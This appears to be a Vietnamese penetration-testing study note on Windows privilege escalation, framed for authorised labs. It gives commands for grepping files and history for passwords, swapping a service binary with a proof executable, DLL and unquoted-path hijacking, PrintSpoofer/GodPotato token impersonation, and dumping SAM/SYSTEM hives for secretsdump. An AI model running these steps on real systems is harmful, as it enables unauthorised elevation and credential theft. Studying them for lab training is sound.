# 06 · Windows privilege escalation — context, quyền kiểm soát và trigger

[Mục lục](../README.md) · [Credential](13-passwords-credentials.md) · [AD](08-active-directory.md)

## Tra cứu nhanh

- [1. SID, token, integrity và UAC](#1-sid-token-integrity-và-uac)
- [2. User, group, OS, architecture và patch](#2-user-group-os-architecture-và-patch)
- [3. Mạng, listener, PID và process](#3-mạng-listener-pid-và-process)
- [4. Ứng dụng cài đặt và dữ liệu người dùng](#4-ứng-dụng-cài-đặt-và-dữ-liệu-người-dùng)
- [5. Tìm credential, config, history và vault có mục tiêu](#5-tìm-credential-config-history-và-vault-có-mục-tiêu)
- [6. Service inventory và registry fallback](#6-service-inventory-và-registry-fallback)
- [7. Tách ba loại quyền](#7-tách-ba-loại-quyền)
- [8. Service binary/config hijacking](#8-service-binaryconfig-hijacking)
- [9. Unquoted service paths — đúng điểm chặn](#9-unquoted-service-paths--đúng-điểm-chặn)
- [10. DLL hijacking — quan sát loader thực](#10-dll-hijacking--quan-sát-loader-thực)
- [11. Scheduled tasks, startup và installer policy](#11-scheduled-tasks-startup-và-installer-policy)
- [12. Token privileges và công cụ proof](#12-token-privileges-và-công-cụ-proof)
- [13. Công cụ tự động và kiểm tra sau khi có quyền](#13-công-cụ-tự-động-và-kiểm-tra-sau-khi-có-quyền)
- [Nguồn và điểm dừng](#nguồn-và-điểm-dừng)

**Một đường leo quyền phải trả lời được:** ai đang chạy → token nào → thành phần nào chạy quyền cao hơn → mình kiểm soát gì → kích hoạt thế nào → bằng chứng identity mới. Các bước thay file/restart chỉ dành cho máy lab được phép và cần hoàn nguyên.

## 1. SID, token, integrity và UAC

| Khái niệm | Dùng để quyết định gì |
| --- | --- |
| SID / group SID | So identity trong token với trustee trong ACL; tên nhóm có thể thay đổi theo ngôn ngữ |
| Primary / impersonation token | Identity của process / thread; không phải thread nào cũng có một token độc lập |
| Privilege | Quyền hệ thống như SeBackup; tách khỏi file permission |
| DACL / ACE | Allow/Deny và quyền trên **đúng object**; owner không đồng nghĩa tự động Full Control |
| Integrity level | Low/Medium/High/System; cùng username có thể chạy ở context khác |
| UAC | Thành viên Administrators có thể đang dùng token bị lọc; cần xem token thực tế |

```cmd
whoami
whoami /user
whoami /groups
whoami /priv
whoami /all
hostname
```

Chú ý Administrators ở trạng thái `Deny only`, integrity level, privilege present/enabled và kiểu phiên remote. `Disabled` có thể là privilege có sẵn nhưng chưa bật; `Absent` không thể tự thêm bằng cách bật flag.

**Sửa diễn giải nguồn:** SID chủ yếu định danh security principal, không phải mọi process. `Zone.Identifier`/Mark-of-the-Web không tự làm mọi executable chạy Low IL. Built-in Administrator cũng chịu policy; không coi “Administrator luôn High” là định luật.

## 2. User, group, OS, architecture và patch

```cmd
net user
net user LAB_USER
net localgroup
net localgroup Administrators
net localgroup "Remote Management Users"
net accounts
systeminfo
quser
qwinsta
```

PowerShell — tên nhóm phụ thuộc ngôn ngữ; có thể tra Administrators bằng SID:

```powershell
Get-LocalUser
Get-LocalGroup | Select-Object Name,SID
Get-LocalGroupMember -SID 'S-1-5-32-544'
Get-CimInstance Win32_OperatingSystem |
    Select-Object Caption,Version,BuildNumber,OSArchitecture
[Environment]::Is64BitOperatingSystem
[Environment]::Is64BitProcess
Get-HotFix | Sort-Object InstalledOn -Descending
```

LocalAccounts cmdlets có thể không có trong process PowerShell 32-bit trên Windows 64-bit; dùng `net.exe` hoặc host PowerShell phù hợp. Hotfix list không là inventory đầy đủ của mọi bản vá. RDP/WinRM còn phụ thuộc user rights, policy, NLA và network; membership riêng lẻ chưa bảo đảm login.

## 3. Mạng, listener, PID và process

```cmd
ipconfig /all
route print
arp -a
netstat -ano
tasklist /v
tasklist /svc
```

```powershell
Get-NetTCPConnection -State Listen | ForEach-Object {
    $Conn = $_
    $Proc = Get-Process -Id $Conn.OwningProcess -ErrorAction SilentlyContinue
    [pscustomobject]@{
        Address = $Conn.LocalAddress
        Port = $Conn.LocalPort
        PID = $Conn.OwningProcess
        Process = $Proc.ProcessName
    }
} | Sort-Object Port

Get-CimInstance Win32_Process |
    Select-Object ProcessId,ParentProcessId,Name,ExecutablePath,CommandLine
```

Tìm service chỉ nghe localhost, NIC/subnet khác và process chạy quyền cao. Command line/path có thể không đọc được với token hiện tại. Dữ liệu config → DB credential → local listener là một chuỗi đáng kiểm tra; xem [Pivot](07-pivot-tunneling.md).

## 4. Ứng dụng cài đặt và dữ liệu người dùng

```powershell
$UninstallKeys = @(
    'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\*'
    'HKLM:\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall\*'
    'HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\*'
)
Get-ItemProperty -Path $UninstallKeys -ErrorAction SilentlyContinue |
    Select-Object DisplayName,DisplayVersion,InstallLocation

Get-ChildItem 'C:\Program Files','C:\Program Files (x86)' -ErrorAction SilentlyContinue
Get-ChildItem "$env:USERPROFILE\Downloads","$env:LOCALAPPDATA","$env:APPDATA" -ErrorAction SilentlyContinue
Get-ChildItem 'C:\Users' -Force
```

Tránh `Win32_Product` như phép inventory mặc định: truy vấn có thể kích hoạt kiểm tra/repair MSI. Dữ liệu registry có thể thiếu app portable hoặc app theo user; đối chiếu process, thư mục và version thực tế.

## 5. Tìm credential, config, history và vault có mục tiêu

Ưu tiên thư mục ứng dụng đang chạy, profile hiện tại, script vận hành, backup, IIS/XAMPP, `.kdbx`, `.pst`, `.ssh`, `.git`, file `.env`. Mở rộng tìm kiếm sau khi có quyền mới; không quét mù mọi ổ ngay từ đầu.

```powershell
$Roots = @($env:USERPROFILE,'C:\xampp','C:\inetpub','C:\Scripts','C:\Backup')
$Files = Get-ChildItem -LiteralPath $Roots -Recurse -Force -File -ErrorAction SilentlyContinue
$Files | Where-Object Extension -in '.txt','.ini','.config','.conf','.cnf','.xml','.json','.yml','.yaml','.ps1','.bat','.vbs','.kdbx','.pst' |
    Select-Object FullName,Length

$Files | Where-Object Extension -in '.txt','.ini','.config','.conf','.xml','.json','.ps1','.bat','.vbs' |
    Select-String -Pattern 'password|passwd|pwd|connectionString|secret|token' -CaseSensitive:$false

Get-ChildItem Env: | Where-Object Name -Match 'pass|secret|token|key'
cmdkey.exe /list
```

Đây là output có thể chứa bí mật: lưu ngoài repo. `cmdkey /list` liệt kê credential target, không hiển thị password và không chứng minh mọi credential dùng được với `runas`.

```powershell
# Session history khác PSReadLine history lưu trên đĩa
Get-History
if (Get-Command Get-PSReadLineOption -ErrorAction SilentlyContinue) {
    $HistoryFile = (Get-PSReadLineOption).HistorySavePath
    Get-Content -LiteralPath $HistoryFile -ErrorAction SilentlyContinue
}
Get-ChildItem 'C:\Users\*\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\*_history.txt' -ErrorAction SilentlyContinue
```

History của user khác cần quyền đọc. `Clear-History` không đồng nghĩa file PSReadLine đã bị xóa. PST, KeePass, SSH key và hash cần quy trình riêng: [Passwords & credentials](13-passwords-credentials.md).

## 6. Service inventory và registry fallback

```powershell
$ServiceName = 'LAB_SERVICE'
Get-CimInstance Win32_Service |
    Select-Object Name,DisplayName,StartName,State,StartMode,PathName

sc.exe qc $ServiceName
sc.exe queryex $ServiceName
sc.exe sdshow $ServiceName

# Dùng khi CIM/WMI không hoạt động hoặc không đủ dữ liệu
Get-ChildItem 'HKLM:\SYSTEM\CurrentControlSet\Services' | ForEach-Object {
    $Props = Get-ItemProperty -LiteralPath $_.PSPath -ErrorAction SilentlyContinue
    [pscustomobject]@{
        Name = $_.PSChildName
        ImagePath = $Props.ImagePath
        ObjectName = $Props.ObjectName
        Start = $Props.Start
    }
} | Format-Table -AutoSize
```

Registry `Start`: 2 = automatic, 3 = manual/demand, 4 = disabled; 0/1 thường liên quan driver. Registry là cấu hình, không phải trạng thái live. Automatic không tự cho quyền restart; service đang stopped vẫn có thể là hướng kiểm tra nếu có cách start.

**Service identity:** LocalSystem có quyền local rất cao và dùng machine identity trên mạng; NetworkService hạn chế hơn tại máy nhưng cũng dùng machine identity; LocalService thường dùng anonymous trên mạng. Service chạy bằng một domain account có thể cho quyền domain khác SYSTEM.

## 7. Tách ba loại quyền

| Object | Câu hỏi | Công cụ |
| --- | --- | --- |
| Executable / DLL / directory | Có thể sửa file hoặc tạo file đúng chỗ không? | icacls, Get-Acl, AccessChk file |
| Service object | Có START, STOP, CHANGE_CONFIG, WRITE_DAC không? | sc sdshow, AccessChk service |
| Registry/config/task | Có thể đổi action/path/config mà process dùng không? | Get-Acl đúng object |

```powershell
$ServiceExe = 'C:\Lab\Service\service.exe'
icacls.exe $ServiceExe
icacls.exe (Split-Path -Parent $ServiceExe)
(Get-Acl -LiteralPath $ServiceExe).Access |
    Format-Table IdentityReference,FileSystemRights,AccessControlType,IsInherited

# Nếu đã có Sysinternals AccessChk đúng kiến trúc
$Account = [System.Security.Principal.WindowsIdentity]::GetCurrent().Name
.\accesschk64.exe -nobanner -v -c $Account $ServiceName
.\accesschk64.exe -nobanner -v $Account $ServiceExe
```

SDDL service thường gặp: `RP` = START, `WP` = STOP, `DC` = CHANGE_CONFIG, `WD` = WRITE_DAC, `WO` = WRITE_OWNER. Đây là quyền theo loại object; không dùng bảng service để diễn giải mọi ACL khác. Phải xét ACE, SID/group, Deny, generic mapping và token hiện tại. Tìm chữ `RP` ở bất kỳ đâu trong SDDL **không** chứng minh user hiện tại được START.

`Get-Service ... | Select CanStop` chỉ mô tả service hỗ trợ thao tác stop; không chứng minh caller có quyền STOP. Dùng access check thay vì thử dừng một service quan trọng để đoán quyền. [Service access rights](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights) · [AccessChk](https://learn.microsoft.com/en-us/sysinternals/downloads/accesschk)

## 8. Service binary/config hijacking

**Điều kiện:** có quyền sửa binary hoặc config liên quan; service identity có quyền cần thiết; architecture đúng; có đường thực thi lại. Backup, hash và path phải được ghi trước khi thay đổi.

Một proof executable trong lab có thể chỉ ghi danh tính, không cần tạo user:

```c
#include <stdlib.h>
int main(void) {
    return system("cmd.exe /c whoami > C:\\Windows\\Temp\\oscp-service-proof.txt");
}
```

Trên Kali, chọn compiler phù hợp architecture:

```bash
x86_64-w64-mingw32-gcc service-proof.c -o service-proof.exe
# Với binary 32-bit, dùng i686-w64-mingw32-gcc
```

Sau khi đã chuyển file và xác nhận đúng service lab, **những lệnh sau thay đổi trạng thái**:

```powershell
$ServiceName = 'LAB_SERVICE'
$ServiceExe = 'C:\Lab\Service\service.exe'
$BackupPath = 'C:\Lab\Service\service.exe.original'
Get-FileHash -Algorithm SHA256 $ServiceExe
sc.exe qc $ServiceName
Copy-Item -LiteralPath $ServiceExe -Destination $BackupPath

Stop-Service -Name $ServiceName
Copy-Item -LiteralPath '.\service-proof.exe' -Destination $ServiceExe
Start-Service -Name $ServiceName
Get-Content -LiteralPath 'C:\Windows\Temp\oscp-service-proof.txt'

# Hoàn nguyên, kiểm tra hash và hoạt động của service
Stop-Service -Name $ServiceName -ErrorAction SilentlyContinue
Copy-Item -LiteralPath $BackupPath -Destination $ServiceExe
Start-Service -Name $ServiceName
Get-FileHash -Algorithm SHA256 $ServiceExe
```

Proof dùng `main` thường không triển khai ServiceMain, nên SCM có thể báo timeout/1053 dù command đã chạy. Phân biệt output proof, identity và sức khỏe service; không kết luận chỉ từ mã start. Nếu không có STOP/START, ghi lại trigger hợp lệ như maintenance/reboot được phép; không tự reboot để thử.

Với `SERVICE_CHANGE_CONFIG`, lệnh `sc.exe config LAB_SERVICE binPath= ...` thay đổi cấu hình, **khác** sửa file. Phải lưu và khôi phục nguyên command line, arguments và quote; không dùng lệnh này như phép enumeration.

## 9. Unquoted service paths — đúng điểm chặn

Với path không quote:

```text
C:\Lab Apps\Vulnerable Service\svc.exe -arg
```

Các ứng viên executable có thể được xét gồm `C:\Lab.exe`, `C:\Lab Apps\Vulnerable.exe`, rồi executable dự kiến. Cần chứng minh đúng ứng viên có thể chiếm và service sẽ chạy lại bằng quyền cao hơn. “Một thư mục bất kỳ trên path writable” chưa đủ.

```powershell
Get-CimInstance Win32_Service | ForEach-Object {
    $Svc = $_
    $CommandLine = $Svc.PathName
    if ($CommandLine -and $CommandLine.Trim() -notmatch '^"') {
        $Match = [regex]::Match($CommandLine.Trim(), '(?i)^(.+?\.exe)(?:\s|$)')
        if ($Match.Success -and $Match.Groups[1].Value -match '\s') {
            [pscustomobject]@{
                Name = $Svc.Name
                ExeCandidate = $Match.Groups[1].Value
                CommandLine = $CommandLine
                StartName = $Svc.StartName
                State = $Svc.State
                StartMode = $Svc.StartMode
            }
        }
    }
}

icacls.exe 'C:\'
icacls.exe 'C:\Lab Apps'
Get-Item -LiteralPath 'C:\Lab.exe','C:\Lab Apps\Vulnerable.exe' -ErrorAction SilentlyContinue
```

Đây là lọc **candidate**, không phải scanner kết luận “vulnerable”. Xác nhận path và executable parser thực tế; khoảng trắng trong arguments sau một executable đã quote không làm executable path thành unquoted.

## 10. DLL hijacking — quan sát loader thực

1. Xác định process/service, identity, binary version và architecture.
2. Procmon: lọc process → hoạt động mở/tìm DLL; theo dõi `NAME NOT FOUND`, `PATH NOT FOUND` và DLL được nạp thành công.
3. Chứng minh process thực sự tìm DLL ở thư mục mình ghi được **trước** bản hợp lệ.
4. Kiểm tra KnownDLLs, manifest/SxS, full path và các loader flags; không áp một thứ tự cố định cho mọi app.
5. Nếu lab dùng DLL proof, khớp architecture/export cần thiết và trigger; hoàn nguyên file.

```powershell
reg.exe query 'HKLM\SYSTEM\CurrentControlSet\Control\Session Manager' /v SafeDllSearchMode
reg.exe query 'HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs'
icacls.exe 'C:\Lab\App'
Get-Process -Name 'LAB_PROCESS' -ErrorAction SilentlyContinue |
    Select-Object -ExpandProperty Modules
```

Build một DLL proof có source được kiểm tra: `x86_64-w64-mingw32-gcc -shared proof.c -o expected.dll`. Không mặc định mọi file DLL cùng tên đều chạy được; tránh làm việc phức tạp trong DllMain/loader lock. **Không tắt SafeDllSearchMode để tự tạo điều kiện khai thác.** [DLL search order](https://learn.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order)

## 11. Scheduled tasks, startup và installer policy

```powershell
schtasks.exe /query /fo LIST /v
$TaskName = 'LAB_TASK'
$TaskPath = '\'
$Task = Get-ScheduledTask -TaskName $TaskName -TaskPath $TaskPath
$Task | Select-Object TaskName,TaskPath,State
$Task.Principal | Format-List UserId,LogonType,RunLevel
$Task.Actions | Format-List Execute,Arguments,WorkingDirectory
$Task.Triggers | Format-List *
$Task | Get-ScheduledTaskInfo

Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run' -ErrorAction SilentlyContinue
Get-ItemProperty 'HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run' -ErrorAction SilentlyContinue
reg.exe query 'HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer' /v AlwaysInstallElevated
reg.exe query 'HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer' /v AlwaysInstallElevated
```

Với task: xem **principal, action, working directory, trigger** và ACL của executable/script/config. Quyền đọc task hoặc nhìn thấy lịch chạy không cho quyền sửa/chạy task. `schtasks /run /tn ...` là thao tác kích hoạt thật, chỉ dùng sau khi được phép trên task lab.

AlwaysInstallElevated chỉ là hướng đáng theo đuổi khi **cả HKLM và HKCU** liên quan bật; không phải cứ một key = 1 là đủ. Startup entry chỉ có ích nếu identity thực thi và quyền ghi tạo ra chênh lệch quyền.

## 12. Token privileges và công cụ proof

| Privilege | Hướng có thể mở | Điều kiện không được bỏ qua |
| --- | --- | --- |
| SeImpersonatePrivilege | Mạo danh token client rồi tạo process | Đúng cơ chế, service, build và token có thể dùng |
| SeAssignPrimaryTokenPrivilege | Gán primary token cho process | Còn cần token/quyền API liên quan; không tự tạo SYSTEM |
| SeBackupPrivilege | Đọc theo backup semantics | API/công cụ cần dùng backup mode; không phải mọi Get-Content vượt ACL |
| SeRestorePrivilege | Ghi/restore và owner theo restore semantics | Không mặc định Copy-Item bỏ qua mọi ACL |
| SeDebugPrivilege | Truy cập process phù hợp | PPL/Credential Guard/bảo vệ khác vẫn ảnh hưởng |
| SeLoadDriverPrivilege | Load driver theo điều kiện OS/policy | Signing, blocklist, build và rủi ro kernel |
| SeShutdownPrivilege | Một trigger reboot có thể có | Không tự cho quyền ghi file/start service |

```powershell
whoami.exe /priv
Get-Service RpcSs,Spooler -ErrorAction SilentlyContinue
reg.exe query 'HKLM\SOFTWARE\Microsoft\Ole' /v EnableDCOM
Get-ChildItem "$env:windir\Microsoft.NET\Framework64" -ErrorAction SilentlyContinue
```

Nếu lab và prerequisites phù hợp, proof nhỏ trước:

```powershell
.\PrintSpoofer64.exe -i -c 'cmd /c whoami'
.\GodPotato-NET4.exe -cmd 'cmd /c whoami'
```

Đây là hai lựa chọn khác cơ chế, không phải chạy nối tiếp bắt buộc. PrintSpoofer phụ thuộc Spooler và điều kiện impersonation; GodPotato cần binary/.NET/OS phù hợp. Không suy từ “Windows mới” rằng mọi Potato đều chạy. Ghi version/build và thông báo lỗi. [PrintSpoofer](https://github.com/itm4n/PrintSpoofer) · [GodPotato](https://github.com/BeichenDream/GodPotato) · [Privilege constants](https://learn.microsoft.com/en-us/windows/win32/secauthz/privilege-constants)

## 13. Công cụ tự động và kiểm tra sau khi có quyền

```powershell
.\winPEASx64.exe
. .\PrivescCheck.ps1
Invoke-PrivescCheck
```

Dùng bản có nguồn/architecture đã xác định; xem help phiên bản. Output là đầu mối, không thay kiểm tra ACL/context/trigger. Không mặc định tắt AV/firewall khi tool bị chặn. [PrivescCheck](https://github.com/itm4n/PrivescCheck)

Sau khi lên quyền: `whoami /all`, xem lại app/config/profile bị từ chối trước đó, local listeners, network và domain context. Trên **lab cho phép thu thập credential**, ví dụ SAM/SYSTEM là dữ liệu nhạy cảm cần lưu riêng:

```cmd
reg.exe save HKLM\SAM C:\Lab\private\sam.hiv
reg.exe save HKLM\SYSTEM C:\Lab\private\system.hiv
```

Phân tích offline trên Kali, không đưa hive/hash/output vào GitHub:

```bash
impacket-secretsdump -sam /path/to/private/sam.hiv -system /path/to/private/system.hiv LOCAL
```

Cần quyền phù hợp và thư mục đích tồn tại. Đây là local account data; không đồng nghĩa lấy được password domain user đang đăng nhập. Thấy session cũng không bảo đảm credential material còn trong memory. Sang [AD](08-active-directory.md) khi có bằng chứng liên quan.

## Nguồn và điểm dừng

[PEN-200 · Module 6](https://app.notion.com/p/8012399fcc0b463c9842b0b8791ff268) · [Flow · Windows](https://app.notion.com/p/3aefc7553bcc80b2b828d6b5d6edfd1b) · [Resource · Windows Priv](https://app.notion.com/p/38ffc7553bcc801f8c3cd93231135ebc). Các sửa lỗi cụ thể có trong [bảng đối chiếu](12-source-audit.md).

**Hoàn tất:** có output xác nhận identity mới, biết quyền local/domain đạt được, đã giữ bằng chứng và hoàn nguyên thay đổi lab.

[← 05 · Linux PE](05-linux-privesc.md) · [07 · Pivot →](07-pivot-tunneling.md)
